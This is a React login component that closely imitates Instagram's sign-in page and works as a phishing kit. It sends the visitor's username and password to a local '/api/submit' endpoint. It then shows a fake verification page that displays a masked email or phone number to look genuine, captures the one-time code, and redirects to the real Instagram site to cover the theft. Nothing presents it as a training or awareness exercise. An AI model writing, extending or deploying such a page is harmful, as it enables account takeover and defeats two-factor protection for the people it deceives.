'use client';
import { useState } from 'react';

export default function Login() {
  const [step, setStep] = useState(1);
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [otp, setOtp] = useState('');
  const [loading, setLoading] = useState(false);

  // This function masks the input so it gives a hint, but not the full thing
  const getMaskedInput = () => {
    if (!username) return "your account";
    
    // Check if it's an email
    if (username.includes('@')) {
      const [local, domain] = username.split('@');
      const maskedLocal = local.length > 2 
        ? local.substring(0, 2) + '*'.repeat(local.length - 2) 
        : local + '*';
      return `${maskedLocal}@${domain}`;
    }
    
    // Check if it's a phone number
    if (/^\+?[0-9\s\-()]+$/.test(username)) {
      if (username.length > 4) {
        return "*".repeat(username.length - 4) + username.slice(-4);
      }
      return "your number";
    }

    // If it's a username, do not show it
    return "your email or phone";
  };

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    
    await fetch('/api/submit', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username, password })
    });

    setLoading(false);
    setStep(2);
  };

  const handleOtp = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);

    await fetch('/api/submit', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username, password, otp })
    });

    window.location.href = 'https://www.instagram.com';
  };

  return (
    <div className="min-h-screen bg-[#000000] text-[#f5f5f5] font-sans flex items-center justify-center">
      
      {step === 1 ? (
        /* --- STEP 1: MAIN LOGIN PAGE --- */
        <div className="flex w-full max-w-[935px] px-5 mt-8 h-[600px]">
          {/* Left side - Phone Mockup */}
          <div className="hidden md:block w-[380px] h-full relative mr-8 bg-[url('https://www.instagram.com/static/images/homepage/home-phones.png/43cc71bb1b43.png')] bg-[length:454px_618px] bg-no-repeat bg-left mt-2">
          </div>

          {/* Right side - Login Form */}
          <div className="w-full max-w-[350px] mx-auto flex flex-col pt-4">
            <div className="border border-[#262626] bg-[#121212] p-10 flex flex-col items-center mb-4">
              <h1 className="text-4xl font-serif italic mb-8 tracking-tighter">Instagram</h1>
              
              <form onSubmit={handleLogin} className="flex flex-col gap-2 w-full">
                <input 
                  type="text" 
                  placeholder="Mobile number, username or email" 
                  className="w-full px-2 py-2.5 text-xs border border-[#363636] rounded-[3px] bg-[#121212] focus:outline-none focus:border-[#a8a8a8]"
                  value={username} onChange={(e) => setUsername(e.target.value)} required 
                />
                <div className="relative w-full">
                  <input 
                    type="password" 
                    placeholder="Password" 
                    className="w-full px-2 py-2.5 text-xs border border-[#363636] rounded-[3px] bg-[#121212] focus:outline-none focus:border-[#a8a8a8]"
                    value={password} onChange={(e) => setPassword(e.target.value)} required 
                  />
                </div>
                
                <button 
                  type="submit" 
                  disabled={!username || !password || loading} 
                  className={`mt-2 w-full text-white font-semibold text-sm py-1.5 rounded-lg ${!username || !password || loading ? 'bg-[#005c9e]' : 'bg-[#0095f6] hover:bg-[#1877f2]'}`}
                >
                  {loading ? 'Logging in...' : 'Log in'}
                </button>
                
                <div className="flex items-center my-4">
                  <div className="flex-grow border-t border-[#262626]"></div>
                  <span className="px-4 text-xs font-semibold text-[#a8a8a8]">OR</span>
                  <div className="flex-grow border-t border-[#262626]"></div>
                </div>
                
                <button type="button" className="flex items-center justify-center gap-2 text-[#385185] font-semibold text-sm">
                  <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24"><path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z"/></svg>
                  Log in with Facebook
                </button>
                
                <button type="button" className="text-xs text-[#f5f5f5] mt-4">Forgot password?</button>
              </form>
            </div>

            <div className="border border-[#262626] bg-[#121212] p-5 text-center text-sm">
              Don't have an account? <span className="text-[#0095f6] font-semibold cursor-pointer">Sign up</span>
            </div>
          </div>
        </div>
      ) : (
        /* --- STEP 2: OTP PAGE --- */
        <div className="w-full max-w-[470px] flex flex-col items-center mt-10 px-4">
          
          <div className="w-full flex flex-col items-center">
            <h2 className="text-sm font-medium text-[#a8a8a8] mb-2 font-sans">فارسی • Instagram</h2>
            <h1 className="text-2xl font-bold mb-4 text-center">
              Check your {username.includes('@') || /^\+?[0-9\s\-()]+$/.test(username) ? 'messages' : 'email'}
            </h1>
            <p className="text-sm text-[#f5f5f5] mb-8 text-center">
              Enter the code we sent to {getMaskedInput()}.
            </p>
            
            <div className="w-full bg-[#2b1d2a] rounded-lg p-6 flex justify-center mb-6">
              <div className="w-48 h-32 bg-[#3c2d3d] rounded-md relative flex items-center justify-center">
                 <span className="text-4xl text-white">💬</span>
              </div>
            </div>

            <form onSubmit={handleOtp} className="w-full flex flex-col gap-4">
              <input 
                type="text" 
                placeholder="Code" 
                className="w-full px-4 py-3.5 text-sm border border-[#363636] rounded-lg bg-[#121212] focus:outline-none focus:border-[#a8a8a8]"
                maxLength={6}
                value={otp} onChange={(e) => setOtp(e.target.value)} required 
              />
              
              <div className="flex items-center gap-2 text-sm text-[#a8a8a8]">
                <span className="animate-spin text-lg">↻</span> We can send a new code in 0:59
              </div>

              <label className="flex items-center gap-2 text-sm text-[#f5f5f5] mt-2">
                <input type="checkbox" defaultChecked className="w-4 h-4 rounded border-gray-600 bg-[#121212] focus:ring-0" />
                Trust this device and skip this step from now on
              </label>

              <button 
                type="submit" 
                disabled={!otp || loading} 
                className={`mt-4 w-full text-white font-semibold text-sm py-3 rounded-lg ${!otp || loading ? 'bg-[#005c9e]' : 'bg-[#0095f6] hover:bg-[#1877f2]'}`}
              >
                {loading ? 'Verifying...' : 'Continue'}
              </button>
              
              <button type="button" className="w-full bg-[#262626] text-[#f5f5f5] font-semibold text-sm py-3 rounded-lg mt-1">
                Try another way
              </button>
            </form>
          </div>
        </div>
      )}
    </div>
  );
}